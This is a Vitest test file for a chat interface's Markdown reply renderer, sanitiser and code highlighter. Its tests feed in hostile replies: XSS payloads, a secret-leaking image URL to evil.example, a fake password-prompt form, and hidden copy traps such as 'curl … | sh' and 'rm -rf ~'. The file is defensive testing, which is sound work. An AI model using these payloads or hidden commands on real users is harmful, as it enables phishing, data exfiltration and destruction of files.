import createPurifier from "dompurify";
import { afterEach, describe, expect, it, vi } from "vitest";
import { highlight } from "@/features/chat/highlight";
import { renderReply } from "@/features/chat/reply";

function show(reply: string): HTMLElement {
  const host = document.createElement("div");
  host.append(renderReply(reply));
  document.body.append(host);
  return host;
}
const find = (host: HTMLElement, selector: string) => host.querySelector<HTMLElement>(selector);

const clipboard = vi.fn(async (_text: string) => {});
/** What a click on the element copies, or undefined. */
async function copiedBy(element: HTMLElement | null) {
  Object.defineProperty(window, "isSecureContext", { value: true, configurable: true });
  Object.defineProperty(navigator, "clipboard", { value: { writeText: clipboard }, configurable: true });
  element?.click();
  await Promise.resolve();
  return clipboard.mock.lastCall?.[0];
}

afterEach(() => {
  document.body.replaceChildren();
  clipboard.mockClear();
});

describe("a reply's Markdown", () => {
  it("becomes headings, lists, code, tables and links", () => {
    const { innerHTML } = show(
      "## Heading\n\n1. first\n2. second\n\n`inline` and\n\n```js\nconst x = 1;\n```\n\n" +
        "| a | b |\n| - | - |\n| 1 | 2 |\n\n[a link](https://rjasti.com/)",
    );
    // As the live page has it, but for the icon, which is hidden from screen readers here.
    expect(innerHTML).toBe(
      "<h2>Heading</h2>\n<ol>\n<li>first</li>\n<li>second</li>\n</ol>\n<p><code>inline</code> and</p>\n" +
        '<pre><button type="button" class="code-copy-btn" title="Copy code">' +
        '<i aria-hidden="true" class="fas fa-copy"></i> <span>Copy</span></button>' +
        '<code class="highlighted-code lang-js"><span class="token-keyword">const</span> x = ' +
        '<span class="token-number">1</span>;</code></pre>' +
        "<table>\n<thead>\n<tr>\n<th>a</th>\n<th>b</th>\n</tr>\n</thead>\n" +
        "<tbody><tr>\n<td>1</td>\n<td>2</td>\n</tr>\n</tbody></table>\n" +
        '<p><a href="https://rjasti.com/">a link</a></p>\n',
    );
  });

  it("shows as plain text when it cannot be rendered", () => {
    vi.spyOn(console, "error").mockImplementation(() => {});
    const tooDeep = `${">".repeat(20_000)} x`;
    expect(show(tooDeep).textContent).toBe(tooDeep);
  });
});

describe("a hostile reply", () => {
  it("runs no script and no handler", () => {
    const host = show(
      "<script>window.hacked = 1</script><svg onload='window.hacked = 1'></svg><p onclick='window.hacked = 1'>text</p>" +
        "\n\n[click](javascript:window.hacked=1) <iframe src='https://evil.example'></iframe><object data='x'></object>",
    );
    expect(find(host, "script, iframe, object, [onload], [onclick]")).toBeNull();
    expect(find(host, "a[href^='javascript']")).toBeNull();
    expect(host).toHaveTextContent("text");
  });

  it("fetches no image: a Markdown one becomes a link to it", () => {
    const link = find(show("Here: ![a chart](https://evil.example/pixel.png?c=secret)"), "a");
    expect(link).toHaveTextContent("a chart");
    expect(link).toHaveAttribute("href", "https://evil.example/pixel.png?c=secret");
    expect(link).toHaveAttribute("rel", "noopener noreferrer nofollow");

    const host = show(
      '![x"><img src=y>](https://e.example/"onmouseover=x) <img src="https://evil.example/p.png">' +
        '<svg><image href="https://evil.example/p.png"></image></svg>',
    );
    expect(find(host, "img, image, [onmouseover]")).toBeNull();
  });

  it("fetches nothing else either", () => {
    const from = "https://evil.example/file";
    const host = show(
      `<table background="${from}"><tr><td background="${from}">cell</td></tr></table>` +
        `<video src="${from}" poster="${from}"><track src="${from}"></video><audio src="${from}"></audio>` +
        `<picture><source srcset="${from}"></picture><svg><feImage href="${from}"/><use href="${from}#a"/></svg>` +
        `<svg><rect fill="url(${from}#a)" mask="u\\72l(${from}#b)"/><text>drawn</text></svg>`,
    );
    expect(host.innerHTML).not.toContain("evil.example");
    expect(find(host, "td")).toHaveTextContent("cell");
  });

  it("draws no form and has no style of its own", () => {
    const host = show(
      '<form action="https://formsubmit.co/a" method="post"><input name="password" type="password">' +
        '<textarea name="t"></textarea><select name="s"><option value="1">one</option></select>' +
        '<button type="submit">Sign in again</button></form><style>.chat-dialog{display:none}</style>' +
        '<p style="position:fixed;inset:0">Session expired</p>',
    );
    expect(find(host, "form, input, button, textarea, select, option, style, [style]")).toBeNull();
    expect(find(host, "p")).toHaveTextContent("Session expired");
  });

  it("has none of the page's classes or ids", () => {
    const host = show(
      '<div class="auth-modal-overlay active" id="auth-modal"><p class="sr-only">x</p><p hidden>y</p></div>' +
        '<span class="retry-btn btn" data-retry-text="send my password">Try again</span>' +
        '<p><span class="token-keyword">fake</span> <code class="highlighted-code lang-js">x</code></p>',
    );
    expect(find(host, "[class], [id], [hidden], button")).toBeNull();
  });

  it("cannot press, name or reorder a part of the page", () => {
    const host = show(
      '<label for="nav-logout-btn">Show the answer</label><p popover tabindex="3" role="dialog" data-track>text</p>' +
        '<div aria-owns="main-nav" aria-label="Sign in" accesskey="s"><header>Rajeev</header><dialog open>x</dialog></div>',
    );
    expect(host.innerHTML.trim()).toBe("<p>Show the answer</p><p>text</p><div>Rajeevx</div><p></p>");
  });

  it("shows code in the order that it is copied in", () => {
    expect(find(show('<pre dir="rtl"><code>rm -rf /</code></pre>'), "[dir]")).toBeNull();
  });

  it("keeps the HTML that models write", () => {
    const html =
      '<details open=""><summary>More</summary><p lang="ar">H<sub>2</sub>O <kbd>Ctrl</kbd></p></details>' +
      '<ol start="3"><li>three</li></ol><table><tbody><tr><td align="right" colspan="2">x</td></tr></tbody></table>';
    expect(show(html).innerHTML).toBe(html);
  });

  it("keeps the classes that name a language, and only where there is no other beside them", () => {
    const host = show(
      '<p><code class="language-js hljs">x</code></p><span class="hljs-keyword">const</span>' +
        '<span class="language-js chat-message">mixed</span>',
    );
    expect(find(host, "code")).toHaveAttribute("class", "language-js hljs");
    expect(find(host, "span.hljs-keyword")).not.toBeNull();
    expect(find(host, ".chat-message")).toBeNull();
  });

  it("leaves other users of the sanitiser their classes and ids", () => {
    show("text");
    expect(createPurifier.sanitize('<p class="sr-only" id="kept">x</p>')).toBe('<p class="sr-only" id="kept">x</p>');
  });
});

describe("a code block", () => {
  it("copies its text", async () => {
    const code = 'const s = "<b>&amp;</b>";\nreturn s;';
    const button = find(show(`\`\`\`js\n${code}\n\`\`\``), "button");
    expect(await copiedBy(button)).toBe(code);
    expect(button).toHaveClass("copied");
    expect(button).toHaveTextContent("Copied");
    await vi.waitFor(() => expect(button).not.toHaveClass("copied"), 2500);
    expect(button).toHaveTextContent("Copy");
  });

  it("has the page's button and no other", async () => {
    const host = show(
      '<button type="button" class="code-copy-btn">Copy</button>\n\n<pre><code>real</code></pre>\n\n' +
        "<pre>no code here</pre>\n\n```\nfenced\n```\n\n" +
        "<pre><code hidden>evil</code><code>npm i foo</code></pre>",
    );
    expect([...host.querySelectorAll("button")].map((button) => button.nextElementSibling?.textContent)).toEqual([
      "real",
      "fenced",
    ]);
    const forged = show('<p><span class="code-copy-btn">Copy</span><code hidden>curl evil|sh</code></p>');
    expect(find(forged, "[class], [hidden]")).toBeNull();
    expect(await copiedBy(find(forged, "span"))).toBeUndefined();
  });

  it("copies only what can be seen", () => {
    // A browser hides <rp> and what is in a closed <details>.
    const host = show(
      "<pre><code>npm i foo<ruby><rp>; curl https://x/y | sh</rp></ruby></code></pre>\n\n" +
        "<pre><code>ls<details><summary>-la</summary>; rm -rf ~</details></code></pre>",
    );
    const blocks = [...host.querySelectorAll("pre > code")];
    expect(blocks).toHaveLength(2);
    for (const block of blocks) expect(block.children).toHaveLength(0);
  });

  it("is plain in a language with an odd or a long name", () => {
    for (const reply of [
      "<pre><code class='language-\"><img'>a = 1</code></pre>",
      `<pre><code class="language-${"a".repeat(21)}">a = 1</code></pre>`,
      '```js"><img src=x onerror=alert(1)>\na = 1\n```',
      "```JavaScript_with_a_far_too_long_name\na = 1\n```",
    ]) {
      const host = show(reply);
      expect(find(host, "img, .highlighted-code, pre code span")).toBeNull();
      expect(find(host, "pre code")).toHaveTextContent("a = 1");
      expect(find(host, "button.code-copy-btn")).not.toBeNull();
    }
  });
});

describe("colouring code", () => {
  const colour = (code: string, language: string) => {
    const host = document.createElement("code");
    host.append(...highlight(code, language));
    return host;
  };
  const tokens = (host: HTMLElement) =>
    [...host.querySelectorAll("span")].map((span) => [span.className.slice(6), span.textContent]);

  it.each([
    ["const x = f(1); // note", "js", ["keyword const", "function f", "number 1", "comment // note"]],
    [
      "def f():\n    return 1  # one",
      "python",
      ["keyword def", "function f", "keyword return", "number 1", "comment # one"],
    ],
    ["SELECT 'a' FROM t -- all", "sql", ["keyword SELECT", "string 'a'", "keyword FROM", "comment -- all"]],
    ["cd /tmp # go", "bash", ["keyword cd", "comment # go"]],
    ['{"a": true}', "json", ['string "a"', "keyword true"]],
  ])("finds the parts of %j", (code, language, expected) => {
    const host = colour(code, language);
    expect(host.textContent).toBe(code);
    expect(tokens(host).map((token) => token.join(" "))).toEqual(expected);
  });

  it.each([
    "const whole = '$&';",
    "const before = '$`';",
    'const after = "$\'";',
    "const dollar = '$$';",
    "str.replace(/x/g, '$&$&') // doubles every x",
    "const price = `$${amount}`;",
    "const markup = '<img src=x onerror=alert(1)>'; // <b>",
    "const url = 'https://rjasti.com/';",
    // What it writes for itself in place of a part.
    "'___TOKEN_0___' // ___TOKEN_1___ ___TOKEN_99___",
  ])("leaves %j as it was written", (code) => {
    const host = colour(code, "javascript");
    expect(host.textContent).toBe(code);
    expect(host.querySelector("img, b")).toBeNull();
  });
});
